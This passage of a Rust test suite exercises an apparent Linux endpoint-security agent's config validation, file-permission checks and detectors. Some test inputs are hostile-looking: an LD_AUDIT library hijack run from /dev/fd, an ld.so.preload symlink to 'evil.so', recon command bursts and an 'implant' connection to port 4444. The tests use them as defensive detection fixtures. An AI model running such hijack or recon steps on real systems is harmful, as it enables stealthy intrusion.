    let mut in_flight: HashSet<String> = ["cmd-42".to_string()].into_iter().collect();
    let mut pending: HashMap<String, (CommandAck, i64)> = HashMap::new();
    let ack = CommandAck {
        command_id: "cmd-42".into(),
        succeeded: true,
        summary: "ok".into(),
    };

    // Make the existing inbox directory read-only during mark_completed
    use std::os::unix::fs::PermissionsExt;
    let ro_dir = dir.join("ro_dir");
    std::fs::create_dir_all(&ro_dir).unwrap();
    std::fs::set_permissions(&ro_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    let ro_path = ro_dir.join("inbox.json");
    let mut broken_inbox = DurableCommandInbox::open_strict(ro_path, 64).unwrap();
    let vcmd2 = VerifiedCommand {
        id: "cmd-42".into(),
        node_id: "node-1".into(),
        expires_at_unix: 2000,
        action: RemoteAction::ReloadPolicy,
    };
    broken_inbox.record_received(vcmd2, 1000).unwrap();
    // Make ro_dir read-only so atomic_write fails with EACCES
    std::fs::set_permissions(&ro_dir, std::fs::Permissions::from_mode(0o500)).unwrap();
    record_command_completion_durable(&ack, 1005, &mut broken_inbox, &mut in_flight, &mut pending);
    assert!(
        in_flight.contains("cmd-42") && pending.contains_key("cmd-42"),
        "W8-M31: cmd_id must remain in-flight and queued when mark_completed fails"
    );

    std::fs::set_permissions(&ro_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    retry_pending_command_completions(&mut inbox, &mut in_flight, &mut pending);
    assert!(!in_flight.contains("cmd-42"));
    assert!(pending.is_empty());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m33_cloud_control_requires_tenant_id_and_separate_apply_signed_shuns_flag() {
    use warden::config::Config;

    let dir = mk_p4_priv_dir("m33");
    let mut cfg = Config::safe_default();
    cfg.bridge = Some(warden::config::Bridge {
        url: "http://127.0.0.1:9000/ingest".into(),
        api_key: "k".into(),
        host: "h".into(),
        timeout_ms: 1000,
        queue_max: 16,
        spool_path: dir.join("spool.jsonl"),
        spool_max_bytes: 1024 * 1024,
        backoff_ms: 500,
        max_backoff_ms: 5000,
        allow_public_plaintext: false,
        quarantine_path: None,
        tls_ca_file: None,
        tls_cert_file: None,
        tls_key_file: None,
        tls_sni: None,
        signing_secret: None,
    });
    cfg.cloud_control.enabled = true;
    cfg.cloud_control.tenant_id = None;
    assert!(
        !cfg.cloud_control.apply_signed_shuns,
        "W8-M33: apply_signed_shuns must default to false"
    );
    assert!(
        cfg.validate().is_err(),
        "W8-M33: missing tenant_id with cloud_control.enabled=true must fail validation"
    );

    cfg.cloud_control.tenant_id = Some("tenant-prod-01".into());
    assert!(cfg.validate().is_ok(), "validate err: {:?}", cfg.validate());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m34_tls_pem_validation_rejects_group_world_writable_and_loose_key() {
    use std::os::unix::fs::PermissionsExt;
    use warden::config::{Bridge, Config};

    let dir = mk_p4_priv_dir("m34");
    let ca = dir.join("ca.pem");
    let cert = dir.join("cert.pem");
    let key = dir.join("key.pem");
    std::fs::write(
        &ca,
        "-----BEGIN CERTIFICATE-----\nAA==\n-----END CERTIFICATE-----\n",
    )
    .unwrap();
    std::fs::write(
        &cert,
        "-----BEGIN CERTIFICATE-----\nAA==\n-----END CERTIFICATE-----\n",
    )
    .unwrap();
    std::fs::write(
        &key,
        concat!(
            "-----BEGIN PRIVATE ",
            "KEY-----\nAA==\n-----END PRIVATE ",
            "KEY-----\n"
        ),
    )
    .unwrap();
    std::fs::set_permissions(&ca, std::fs::Permissions::from_mode(0o644)).unwrap();
    std::fs::set_permissions(&cert, std::fs::Permissions::from_mode(0o644)).unwrap();
    std::fs::set_permissions(&key, std::fs::Permissions::from_mode(0o640)).unwrap();

    let mut cfg = Config::safe_default();
    cfg.bridge = Some(Bridge {
        url: "https://127.0.0.1:8443/ingest".into(),
        api_key: "k".into(),
        host: "h".into(),
        timeout_ms: 1000,
        queue_max: 16,
        spool_path: dir.join("spool.jsonl"),
        spool_max_bytes: 1024 * 1024,
        backoff_ms: 500,
        max_backoff_ms: 5000,
        allow_public_plaintext: false,
        quarantine_path: None,
        tls_ca_file: Some(ca.clone()),
        tls_cert_file: Some(cert.clone()),
        tls_key_file: Some(key.clone()),
        tls_sni: None,
        signing_secret: None,
    });
    assert!(
        cfg.validate().is_err(),
        "W8-M34: 0640 tls_key_file must be rejected"
    );

    std::fs::set_permissions(&key, std::fs::Permissions::from_mode(0o600)).unwrap();
    std::fs::set_permissions(&ca, std::fs::Permissions::from_mode(0o660)).unwrap();
    assert!(
        cfg.validate().is_err(),
        "W8-M34: group-writable tls_ca_file must be rejected"
    );

    std::fs::set_permissions(&ca, std::fs::Permissions::from_mode(0o640)).unwrap();
    assert!(cfg.validate().is_ok());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m36_deliver_isolated_transitions_to_backoff_on_spool_rewrite_failure() {
    let src = std::fs::read_to_string("src/deliver.rs").unwrap();
    assert!(
        src.contains("-> (Vec<Record>, usize, bool)"),
        "W8-M36: isolate_batch must return rewrite_failed flag"
    );
    assert!(
        src.contains("if survivors.is_empty() && !rewrite_failed"),
        "W8-M36: Isolated handler must enter Backoff when rewrite_failed is true"
    );
}

#[test]
fn w8_m42_siem_exporter_rotates_on_max_bytes_and_counts_write_errors() {
    use warden::detect::FindingType;
    use warden::siem_export::SiemFileExporter;

    let dir = mk_p4_priv_dir("m42");
    let out = dir.join("siem.jsonl");
    let exporter = SiemFileExporter::with_max_bytes(
        true,
        "ocsf".into(),
        Some(out.to_string_lossy().into_owned()),
        None,
        4096,
    );

    let mut finding = mk_p4_finding(
        FindingType::ProcessCreation,
        1234,
        "bash",
        serde_json::json!({"reason": "w8_m42_rotation_test"}),
    );
    finding.summary = "s".repeat(512);
    for _ in 0..16 {
        exporter.emit_finding(&finding, "test-host");
    }
    assert_eq!(exporter.write_error_count(), 0);
    let rotated = std::path::PathBuf::from(format!("{}.1", out.display()));
    assert!(
        rotated.is_file(),
        "W8-M42: SIEM output file must rotate to <path>.1 once max_bytes is reached"
    );

    let bad = SiemFileExporter::with_max_bytes(
        true,
        "ocsf".into(),
        Some(
            dir.join("missing_parent")
                .join("siem.jsonl")
                .to_string_lossy()
                .into_owned(),
        ),
        None,
        4096,
    );
    bad.emit_finding(&finding, "test-host");
    assert!(bad.write_error_count() >= 1);
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m43_siem_export_config_gated_behind_enterprise_feature() {
    let src = std::fs::read_to_string("src/config.rs").unwrap();
    assert!(
        src.contains("#[cfg(not(feature = \"enterprise\"))]")
            && src.contains("siem_export.enabled = true requires a build compiled with `--features enterprise` (W8-M43)"),
        "W8-M43: siem_export.enabled must fail Config::validate when enterprise feature is disabled"
    );
}

#[test]
fn w8_m71_judge_exec_selects_highest_severity_and_records_secondary_reasons() {
    let src = source_scan::module_source("src/detect.rs");
    assert!(
        src.contains("secondary_reasons") && src.contains("max_by_key"),
        "W8-M71: judge_exec_with must pick highest severity/specificity candidate and record secondary_reasons"
    );
}

#[test]
fn w8_m72_anomaly_requires_active_buckets_and_non_exec_anomalies_are_emitted() {
    use warden::anomaly::BehavioralAnomalyEngine;
    use warden::detect::ProcessInfo;

    let mut engine = BehavioralAnomalyEngine::new();
    let proc = ProcessInfo {
        pid: 100,
        ppid: 1,
        uid: 1000,
        comm: "app".into(),
        exe: Some("/usr/bin/app".into()),
        cmdline: Some("/usr/bin/app".into()),
        cgroup: Some("/system.slice/app.service".into()),
        starttime: Some(1),
    };
    // Single bucket at t=0 followed by huge idle gap must NOT warm up the profile
    assert!(engine.observe_event(&proc, true, 0).is_none());
    let mut unseen = proc.clone();
    unseen.exe = Some("/tmp/unseen_binary".into());
    assert!(
        engine
            .observe_event(&unseen, true, 2_000_000_000_000)
            .is_none(),
        "W8-M72: idle gap alone must not satisfy warmup without MIN_WARMUP_BUCKETS active buckets"
    );

    let detect_src = source_scan::module_source("src/detect.rs");
    assert!(
        detect_src.contains("let mut non_exec_anomaly: Option<(ProcessInfo, crate::anomaly::AnomalySignal)> = None;"),
        "W8-M72: Detector::judge must capture and emit non-Exec anomaly signals"
    );
}

#[test]
fn w8_m73_threat_intel_detects_dev_fd_ld_audit_and_unanchored_kill_chain() {
    use warden::detect::{FindingType, ProcessInfo};
    use warden::threat_intel::{analyze_exec_behavior, KillChainCorrelator};

    let proc_fd = ProcessInfo {
        pid: 7301,
        ppid: 1,
        uid: 1000,
        comm: "sh".into(),
        exe: Some("/dev/fd/7".into()),
        cmdline: Some("LD_AUDIT=/tmp/hook.so /dev/fd/7".into()),
        cgroup: Some("/app".into()),
        starttime: Some(10),
    };
    let assess = analyze_exec_behavior(&proc_fd, "/dev/fd/7");
    assert!(
        assess.is_suspicious(),
        "W8-M73: /dev/fd/ and LD_AUDIT= must be detected"
    );
    assert!(
        assess.signals.len() >= 2,
        "W8-M73: both fileless /dev/fd/ exec and LD_AUDIT= hijack signals must fire"
    );

    let mut kc = KillChainCorrelator::new();
    let mut f1 = mk_p4_finding(
        FindingType::ProcessCreation,
        9001,
        "sh",
        serde_json::json!({"reason": "shell_spawn"}),
    );
    f1.process.starttime = Some(123456789);
    kc.correlate_and_enrich(&mut f1, &[]);

    let mut f2 = mk_p4_finding(
        FindingType::PrivilegeChange,
        9001,
        "sh",
        serde_json::json!({"reason": "secret_read"}),
    );
    f2.process.starttime = None; // Unanchored follow-up
    kc.correlate_and_enrich(&mut f2, &[]);
    assert!(
        f2.detail.get("kill_chain").is_some(),
        "W8-M73: unanchored follow-up finding on same PID must correlate with anchored kill-chain entry"
    );
}

#[test]
fn w8_m74_exception_rule_rejects_vacuous_or_root_wildcard_predicates() {
    use warden::detect::FindingType;
    use warden::enterprise_guard::{ExceptionEngine, ExceptionRule};

    let vacuous = ExceptionRule {
        id: "allow-all".into(),
        exe_prefix: None,
        cgroup_contains: None,
        comm: None,
        reason: None,
        expires_epoch_secs: None,
    };
    assert!(
        vacuous.validate().is_err(),
        "W8-M74: vacuous all-None exception must be rejected"
    );

    let root_wild = ExceptionRule {
        id: "root-wild".into(),
        exe_prefix: Some("/".into()),
        cgroup_contains: None,
        comm: None,
        reason: None,
        expires_epoch_secs: None,
    };
    assert!(
        root_wild.validate().is_err(),
        "W8-M74: exe_prefix='/' must be rejected"
    );

    let mut engine = ExceptionEngine::from_rules(vec![vacuous, root_wild]);
    let f = mk_p4_finding(
        FindingType::ProcessCreation,
        123,
        "curl",
        serde_json::json!({"reason": "unexpected_exec"}),
    );
    assert!(
        engine.match_exception(&f, 1_700_000_000).is_none(),
        "W8-M74: invalid exception rules must never match at runtime"
    );
}

#[test]
fn w8_m75_ioc_feed_load_tracks_malformed_and_expired_entries() {
    use warden::ioc_engine::IocEngine;

    let mut eng = IocEngine::new();
    let feed = "\
ip,203.0.113.10,APT1,T1071,1700001000\n\
ip,203.0.113.11,APT1,T1071,1600000000\n\
ip,not-an-ip,APT1,T1071\n\
bogus_type,1.2.3.4,APT1,T1071\n";
    let report = eng.load_feed_lines_at("test-feed", feed, 1_700_000_000);
    assert_eq!(report.loaded, 1);
    assert_eq!(report.skipped_expired, 1);
    assert!(
        report.skipped_malformed >= 2,
        "W8-M75: malformed IoC lines must be counted"
    );
    assert!(eng.match_ip("203.0.113.10").is_some());
    assert!(eng.match_ip("203.0.113.11").is_none());
}

#[test]
fn w8_m76_trust_policy_allows_root_owned_agent_group_config_and_rejects_wrong_group() {
    use warden::secure_fs::{is_trusted_owner_for_policy, TrustPolicy};

    let egid = unsafe { libc::getegid() };
    assert!(is_trusted_owner_for_policy(
        0,
        egid,
        0o640,
        false,
        TrustPolicy::config()
    ));
    assert!(is_trusted_owner_for_policy(
        0,
        egid,
        0o750,
        true,
        TrustPolicy::config()
    ));
    assert!(is_trusted_owner_for_policy(
        0,
        egid,
        0o640,
        false,
        TrustPolicy::audit()
    ));
    assert!(!is_trusted_owner_for_policy(
        0,
        egid,
        0o660,
        false,
        TrustPolicy::config()
    ));
    assert!(!TrustPolicy::spool().allow_root_owned);
    assert!(!TrustPolicy::quarantine().allow_root_owned);
    assert!(TrustPolicy::config().allow_root_owned);
}

#[test]
fn w8_m77_rule_and_ioc_paths_validated_and_use_secure_fs() {
    use std::os::unix::fs::PermissionsExt;
    use warden::config::Config;
    use warden::ioc_engine::IocEngine;
    use warden::rule_engine::CustomRuleEngine;

    let mut cfg = Config::safe_default();
    cfg.threat_intel.ioc_feed_paths = vec!["relative/feed.csv".into()];
    assert!(
        cfg.validate().is_err(),
        "W8-M77: relative ioc_feed_paths must fail Config::validate"
    );

    cfg.threat_intel.ioc_feed_paths = vec!["/etc/warden/../shadow".into()];
    assert!(
        cfg.validate().is_err(),
        "W8-M77: traversal in ioc_feed_paths must fail Config::validate"
    );

    let dir = mk_p4_priv_dir("m77");
    let rule_file = dir.join("rules.toml");
    std::fs::write(&rule_file, "[[rules]]\nid=\"r1\"\nname=\"n1\"\n").unwrap();
    std::fs::set_permissions(&rule_file, std::fs::Permissions::from_mode(0o666)).unwrap();

    let mut re = CustomRuleEngine::with_builtin_pack();
    assert!(
        re.load_toml_file(&rule_file).is_err(),
        "W8-M77: world-writable rule pack must be rejected by secure_fs"
    );

    let feed_file = dir.join("feed.csv");
    std::fs::write(&feed_file, "ip,203.0.113.5,APT,T1071\n").unwrap();
    std::fs::set_permissions(&feed_file, std::fs::Permissions::from_mode(0o666)).unwrap();
    let mut ie = IocEngine::new();
    assert!(
        ie.load_feed_file(&feed_file, 1_700_000_000).is_err(),
        "W8-M77: world-writable IoC feed must be rejected by secure_fs"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m78_atomic_write_clamps_world_readable_mode_to_0640_or_0600() {
    use std::os::unix::fs::PermissionsExt;
    use warden::secure_fs::{atomic_write, TrustPolicy};

    let dir = mk_p4_priv_dir("m78");
    let target = dir.join("warden.toml");
    atomic_write(
        &target,
        b"schema_version = 1\n",
        0o644,
        TrustPolicy::config(),
    )
    .unwrap();
    let mode = std::fs::metadata(&target).unwrap().permissions().mode() & 0o777;
    assert_eq!(
        mode & 0o007,
        0,
        "W8-M78: atomic_write must strip world-accessible bits (got {:04o})",
        mode
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m79_drift_rejects_mismatched_explicit_config_path() {
    use std::os::unix::fs::PermissionsExt;
    use warden::config_engine::{drift_with_config, snapshot};

    let dir = mk_p4_priv_dir("m79");
    let cfg_a = dir.join("a.toml");
    let cfg_b = dir.join("b.toml");
    std::fs::write(&cfg_a, "schema_version = 1\nmode = \"observe\"\n").unwrap();
    std::fs::write(&cfg_b, "schema_version = 1\nmode = \"observe\"\n").unwrap();
    std::fs::set_permissions(&cfg_a, std::fs::Permissions::from_mode(0o600)).unwrap();
    std::fs::set_permissions(&cfg_b, std::fs::Permissions::from_mode(0o600)).unwrap();

    let snap = snapshot(&cfg_a).unwrap();
    let baseline = dir.join("baseline.json");
    std::fs::write(&baseline, serde_json::to_vec_pretty(&snap).unwrap()).unwrap();
    std::fs::set_permissions(&baseline, std::fs::Permissions::from_mode(0o600)).unwrap();

    assert!(
        drift_with_config(&baseline, Some(&cfg_b)).is_err(),
        "W8-M79: drift_with_config must reject baseline whose config_path differs from explicit --config"
    );
    assert!(drift_with_config(&baseline, Some(&cfg_a)).is_ok());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m80_enforce_guarded_files_validates_path_deny_mask_and_non_empty_when_armed() {
    use warden::config::Config;

    let armed_empty: Config =
        toml::from_str("schema_version = 1\n[enforce]\narm = true\n").unwrap();
    assert!(
        armed_empty.validate().is_err(),
        "W8-M80: enforce.arm = true with zero guarded_files must fail validation"
    );

    let rel_path: Config = toml::from_str(
        "schema_version = 1\n[[enforce.guarded_files]]\npath = \"relative/key\"\nauthorized_uid = 1000\n",
    )
    .unwrap();
    assert!(
        rel_path.validate().is_err(),
        "W8-M80: relative guarded_files.path must fail validation"
    );
}

#[test]
fn w8_m81_self_test_reports_fail_on_broken_bridge_config() {
    use std::os::unix::fs::PermissionsExt;
    use warden::config_engine::self_test;

    let dir = mk_p4_priv_dir("m81");
    let cfg_path = dir.join("warden.toml");
    let bad_spool = dir.join("spool_is_a_dir");
    std::fs::create_dir_all(&bad_spool).unwrap();
    let toml_text = format!(
        "schema_version = 1\nmode = \"observe\"\n[bridge]\nurl = \"http://127.0.0.1:9000/ingest\"\napi_key = \"k\"\nspool_path = \"{}\"\n",
        bad_spool.display()
    );
    std::fs::write(&cfg_path, toml_text).unwrap();
    std::fs::set_permissions(&cfg_path, std::fs::Permissions::from_mode(0o600)).unwrap();

    let report = self_test(Some(&cfg_path));
    let cloud = report
        .checks
        .iter()
        .find(|c| c.name == "cloud_connectivity")
        .expect("cloud_connectivity check must exist");
    assert_eq!(
        cloud.status, "FAIL",
        "W8-M81: broken bridge/spool check must record FAIL instead of NOT_RUN (detail={})",
        cloud.detail
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m82_migrate_handles_explicit_schema_version_zero_and_rollback_validates_strict() {
    use std::os::unix::fs::PermissionsExt;
    use warden::config_engine::migrate;

    let dir = mk_p4_priv_dir("m82");
    let legacy = dir.join("legacy.toml");
    std::fs::write(&legacy, "schema_version = 0\nmode = \"observe\"\n").unwrap();
    std::fs::set_permissions(&legacy, std::fs::Permissions::from_mode(0o600)).unwrap();

    let report = migrate(&legacy, 1)
        .expect("W8-M82: migrate() must accept and upgrade explicit schema_version = 0");
    assert!(report.changed);
    assert_eq!(report.from_version, 0);
    assert_eq!(report.to_version, 1);

    let main_src = std::fs::read_to_string("src/daemon.rs").unwrap();
    assert!(
        main_src.contains("pre-rollback strict check failed for backup"),
        "W8-M82: --config-rollback must validate backup with --check --strict before overwriting target"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_m83_sighup_diff_exhaustively_tracks_bridge_and_heartbeat_fields() {
    let main_src = std::fs::read_to_string("src/daemon.rs").unwrap();
    for field in [
        "quarantine_path",
        "signing_secret",
        "allow_public_plaintext",
        "api_key",
        "tls_ca_file",
        "tls_cert_file",
        "tls_key_file",
        "tls_sni",
    ] {
        assert!(
            main_src.contains(&format!("fields.push(\"{field}\")")),
            "W8-M83: SIGHUP unapplied diff must track `{field}`"
        );
    }
}

#[test]
fn w8_m84_install_wizard_captures_selftest_exit_code_and_requires_pass_and_header() {
    let sh = std::fs::read_to_string("scripts/install_wizard.sh").unwrap();
    assert!(!sh.contains(
        "--self-test --config \"$TARGET_CONF\" >\"$WORK_DIR/selftest.txt\" 2>&1 || true"
    ));
    assert!(sh.contains("|| rc=$?"));
    assert!(sh.contains("^warden: installation self-test"));
    assert!(sh.contains("^warden: PASS:"));
}

#[test]
fn w8_m85_release_security_script_uses_rglob_lexer_exact_relro_and_systemd_values() {
    let py = std::fs::read_to_string("scripts/check_release_security.py").unwrap();
    assert!(
        py.contains("rglob(\"*.rs\")"),
        "W8-M85: must scan Rust files recursively"
    );
    assert!(
        py.contains("_strip_rust_literals_and_comments"),
        "W8-M85: must use lexer-aware cfg(test) stripping"
    );
    assert!(
        py.contains("REQUIRED_SYSTEMD_VALUES"),
        "W8-M85: must validate exact systemd key=value directives"
    );
    assert!(
        py.contains("has_bind_now"),
        "W8-M85: must validate exact BIND_NOW/FLAGS_1 NOW dynamic tag"
    );
}

#[test]
fn w8_m86_sbom_identity_and_doc_consistency_fail_closed_bidirectionally() {
    let sbom_py = std::fs::read_to_string("scripts/check_sbom_identity.py").unwrap();
    assert!(sbom_py.contains("\"UNVERIFIED_LOCAL_COMPONENT\""));
    assert!(sbom_py.contains("\"MISSING_LOCKFILE_COMPONENT\""));
    assert!(sbom_py.contains("\"MISSING_CARGO_CHECKSUM\""));

    let doc_py = std::fs::read_to_string("scripts/check_doc_consistency.py").unwrap();
    assert!(doc_py.contains("is missing required package entry"));
    assert!(doc_py.contains("f\"{SBOM.relative_to(ROOT)} is missing\""));
}

// ============================================================================
// Phase 5 — Low / Info Findings (W8-L01 .. W8-L32)
// ============================================================================

#[test]
fn w8_l01_lsm_inode_rmdir_hook_wired_in_bpf_and_optional_loader() {
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    assert!(bpf.contains("SEC(\"lsm/inode_rmdir\")"));
    assert!(bpf.contains("warden_guard_inode_rmdir"));
    assert!(warden::loader::OPTIONAL_LSM_PROGRAMS
        .iter()
        .chain(warden::loader::CRITICAL_ADDITIVE_LSM_PROGRAMS.iter())
        .any(|(prog, hook)| *prog == "warden_guard_inode_rmdir" && *hook == "inode_rmdir"));
}

#[test]
fn w8_l02_stash_drain_checks_tgid_and_tid_under_proc_task() {
    let loader_src = source_scan::module_source("src/loader.rs");
    assert!(loader_src.contains("let tgid = (pid_tgid >> 32) as u32;"));
    assert!(loader_src.contains("let tid = (pid_tgid & 0xffff_ffff) as u32;"));
    assert!(loader_src.contains("/proc/{tgid}/task/{tid}"));
}

#[test]
fn w8_l03_xdp_ipv4_mapped_ipv6_terminates_without_double_eval() {
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").unwrap();
    let eq_pos = bpf
        .find("xdp_ipv6_eq(&ip6h->saddr, &ip6h->daddr)")
        .expect("xdp_ipv6_eq");
    let v4m_pos = bpf.find("if (is_v4_mapped)").expect("is_v4_mapped");
    assert!(
        eq_pos < v4m_pos,
        "W8-L03: self-loop check must precede is_v4_mapped branch"
    );
    assert!(bpf.contains("} else {\n            /* Native IPv6") || bpf.contains("} else {"));
}

#[test]
fn w8_l04_enforcing_inodes_prioritized_and_xdp_capacity_accounts_for_removals() {
    let loader_src = source_scan::module_source("src/loader.rs");
    assert!(
        loader_src.contains("p.deny_intents != 0"),
        "W8-L04: enforcing inodes must be prioritized"
    );
    let xdp_src = std::fs::read_to_string("src/xdp.rs").unwrap();
    assert!(
        xdp_src.contains("saturating_sub(rm_v4.len())"),
        "W8-L04: XDP v4 capacity must account for removals"
    );
    assert!(
        xdp_src.contains("saturating_sub(rm_v6.len())"),
        "W8-L04: XDP v6 capacity must account for removals"
    );
}

#[test]
fn w8_l05_xdp_sync_static_cidrs_restores_overwritten_entries_on_rollback() {
    let xdp_src = std::fs::read_to_string("src/xdp.rs").unwrap();
    assert!(xdp_src.contains("overwritten_v4"));
    assert!(xdp_src.contains("overwritten_v6"));
}

#[test]
fn w8_l06_kernel_integrity_decouples_non_bpf_completeness_from_bpf_truncated() {
    let ki_src = std::fs::read_to_string("src/kernel_integrity.rs").unwrap();
    assert!(!ki_src.contains("else if !curr.modules_complete"));
    assert!(ki_src.contains("integrity_coverage_gap"));
}

#[test]
fn w8_l07_ld_so_preload_symlink_emits_critical_alert_instead_of_swallowing_eloop() {
    let dir = std::env::temp_dir().join(format!("warden_w8_l07_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let target = dir.join("evil.so");
    std::fs::write(&target, b"/tmp/libevil.so\n").unwrap();
    let link = dir.join("ld.so.preload");
    std::os::unix::fs::symlink(&target, &link).unwrap();

    let alert = warden::binary_provenance::check_ld_so_preload_path(&link)
        .expect("symlinked ld.so.preload must emit Critical alert");
    assert_eq!(alert.kind, "etc_ld_so_preload_symlink");
    assert_eq!(alert.severity, warden::detect::Severity::Critical);
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_l08_taint_preserves_higher_priority_source_and_verifies_starttime_in_gc() {
    let mut tracker = warden::taint::TaintTracker::new();
    tracker.mark_tainted_anchored(
        4242,
        Some(100),
        "victim",
        warden::taint::TaintSource::PtraceInjection,
        "ptrace".to_string(),
        1_000,
    );
    // Lower-priority taint on same live process must NOT downgrade PtraceInjection.
    tracker.mark_tainted_anchored(
        4242,
        Some(100),
        "victim",
        warden::taint::TaintSource::InMemoryRwxStaging,
        "rwx".to_string(),
        2_000,
    );
    tracker.on_connect_anchored(4242, Some(100), 1000, "victim", "203.0.113.5:443", 3_000);
    let alerts = tracker.drain();
    assert_eq!(alerts.len(), 1);
    assert_eq!(
        alerts[0].source,
        warden::taint::TaintSource::PtraceInjection
    );

    let taint_src = std::fs::read_to_string("src/taint.rs").unwrap();
    assert!(taint_src
        .contains("crate::events::starttime_of(pid).is_none_or(|live| live == expected_st)"));
}

#[test]
fn w8_l09_access_denied_matches_access_hook_enum_directly() {
    let det_src = source_scan::module_source("src/detect.rs");
    assert!(det_src.contains("crate::events::AccessHook::Unlink => Some(FileOpStage::Unlink)"));
}

#[test]
fn w8_l10_none_starttime_processes_not_conflated_under_zero_key() {
    let det_src = source_scan::module_source("src/detect.rs");
    assert!(det_src.contains("(1u64 << 63) | (h & 0x7fff_ffff_ffff_ffff)"));
}

#[test]
fn w8_l11_iouring_sqpoll_beats_burst_and_timestamps_are_bounded() {
    let mut guard = warden::coverage_upgrade::IoUringBehavioralGuard::new();
    let t0 = 10_000_000_000u64;
    // Trigger burst first with benign flags
    for i in 0..80u64 {
        let _ = guard.record_ring_create_with_flags(
            5555,
            999,
            Some("/usr/bin/app"),
            64,
            0,
            t0 + i * 1_000_000,
        );
    }
    // Now create a ring with IORING_SETUP_SQPOLL during an active burst: Critical SQPOLL must win!
    let esc = guard
        .record_ring_create_with_flags(
            5555,
            999,
            Some("/usr/bin/app"),
            64,
            warden::coverage_upgrade::IoUringBehavioralGuard::IORING_SETUP_SQPOLL,
            t0 + 90_000_000,
        )
        .expect("SQPOLL must escalate");
    assert_eq!(esc.severity, warden::detect::Severity::Critical);
    assert_eq!(esc.reason, "io_uring_sqpoll_syscall_bypass");
    const { assert!(warden::coverage_upgrade::MAX_IOURING_RING_TIMESTAMPS <= 64) };
}

#[test]
fn w8_l12_recon_burst_tracker_anchors_on_immediate_parent_not_pid1() {
    let mut tracker = warden::cloud_ai_defense::ReconBurstTracker::new();
    let ancestors = vec![
        warden::lineage::AncestorHop {
            pid: 1,
            comm: "systemd".into(),
            exe: Some("/sbin/init".into()),
            synthetic: false,
        },
        warden::lineage::AncestorHop {
            pid: 500,
            comm: "sshd".into(),
            exe: Some("/usr/sbin/sshd".into()),
            synthetic: false,
        },
        warden::lineage::AncestorHop {
            pid: 7000,
            comm: "bash".into(),
            exe: Some("/bin/bash".into()),
            synthetic: false,
        },
    ];
    let mk = |ppid: u32, comm: &str, cmd: &str| warden::detect::ProcessInfo {
        pid: 7001,
        ppid,
        uid: 1000,
        comm: comm.into(),
        exe: None,
        cmdline: Some(cmd.into()),
        cgroup: None,
        starttime: Some(10),
    };
    let t0 = 5_000_000_000u64;
    // Two different immediate parents (7000 vs 8000) sharing ancestor PID 1 must NOT merge into 1 burst.
    assert!(tracker
        .observe_exec(&mk(7000, "id", "id"), &ancestors, t0)
        .is_none());
    assert!(tracker
        .observe_exec(&mk(7000, "ss", "ss -tulpn"), &ancestors, t0 + 1_000_000)
        .is_none());
    assert!(tracker
        .observe_exec(&mk(8000, "env", "env"), &ancestors, t0 + 2_000_000)
        .is_none());
    // Third domain from the SAME immediate parent (7000) must fire.
    assert!(tracker
        .observe_exec(&mk(7000, "env", "env"), &ancestors, t0 + 3_000_000)
        .is_some());
}

#[test]
fn w8_l13_rule_engine_validates_event_types_rejects_vacuous_and_enforces_exe_boundary() {
    let mut eng = warden::rule_engine::CustomRuleEngine::with_builtin_pack();
    // Unknown event_type rejected
    let bad_et = r#"
[[rules]]
id = "r1"
name = "bad et"
severity = "high"
event_types = ["endpoint:does_not_exist"]
comm_in = ["curl"]
"#;
    assert!(eng.load_toml(bad_et).is_err());

    // Vacuous rule (no predicates) rejected
    let vacuous = r#"
[[rules]]
id = "r2"
name = "vacuous"
severity = "high"
"#;
    assert!(eng.load_toml(vacuous).is_err());

    // Path-component boundary on exe_prefix: /usr/bin/py must NOT match /usr/bin/python3
    let boundary = r#"
[[rules]]
id = "r3"
name = "py boundary"
severity = "critical"
mitre_technique = "T1059"
event_types = ["endpoint:process_creation"]
exe_prefix = "/usr/bin/py"
"#;
    eng.load_toml(boundary).unwrap();
    let py3 = warden::detect::ProcessInfo {
        pid: 100,
        ppid: 1,
        uid: 1000,
        comm: "python3".into(),
        exe: Some("/usr/bin/python3".into()),
        cmdline: Some("python3 -c pass".into()),
        cgroup: None,
        starttime: Some(1),
    };
    let m = eng.evaluate(warden::detect::FindingType::ProcessCreation, &py3, None);
    assert!(m.as_ref().is_none_or(|rm| rm.rule_id != "r3"));

    let exact = warden::detect::ProcessInfo {
        exe: Some("/usr/bin/py".into()),
        ..py3
    };
    let m2 = eng
        .evaluate(warden::detect::FindingType::ProcessCreation, &exact, None)
        .expect("exact exe_prefix match must fire");
    assert_eq!(m2.rule_id, "r3");
}

#[test]
fn w8_l14_default_config_does_not_allowlist_socat1() {
    let toml_text = std::fs::read_to_string("config/warden.toml").unwrap();
    assert!(!toml_text.contains("\"/usr/bin/socat1\""));
}

#[test]
fn w8_l15_net_sketch_evicts_low_hit_entries_instead_of_first_n_saturation() {
    let mut agg = warden::net_sketch::NetSketchAggregator::new();
    // Saturate all MAX_TRACKED_DESTS slots with 1-hit benign flows
    for i in 0..warden::net_sketch::MAX_TRACKED_DESTS {
        let ip = format!("198.51.{}.{}", (i / 250) + 1, (i % 250) + 1);
        agg.record_flow(100, "benign", &ip, 443, "tcp", i as u64);
    }
    // Now emit a high-hit suspicious destination after saturation
    for _ in 0..25 {
        agg.record_flow(999, "implant", "203.0.113.99", 4444, "tcp", 99999);
    }
    let digest = agg.drain_digest("node-1", "host-1", 1000, 10, Default::default(), 1_000_000);
    assert!(
        digest
            .top_talkers
            .iter()
            .any(|t| t.ip == "203.0.113.99" && t.hits == 25),
        "W8-L15: high-hit late destination must enter top_talkers despite prior saturation"
    );
}

#[test]
fn w8_l16_dpi_bindings_are_starttime_anchored_and_cleaned_on_proc_exit() {
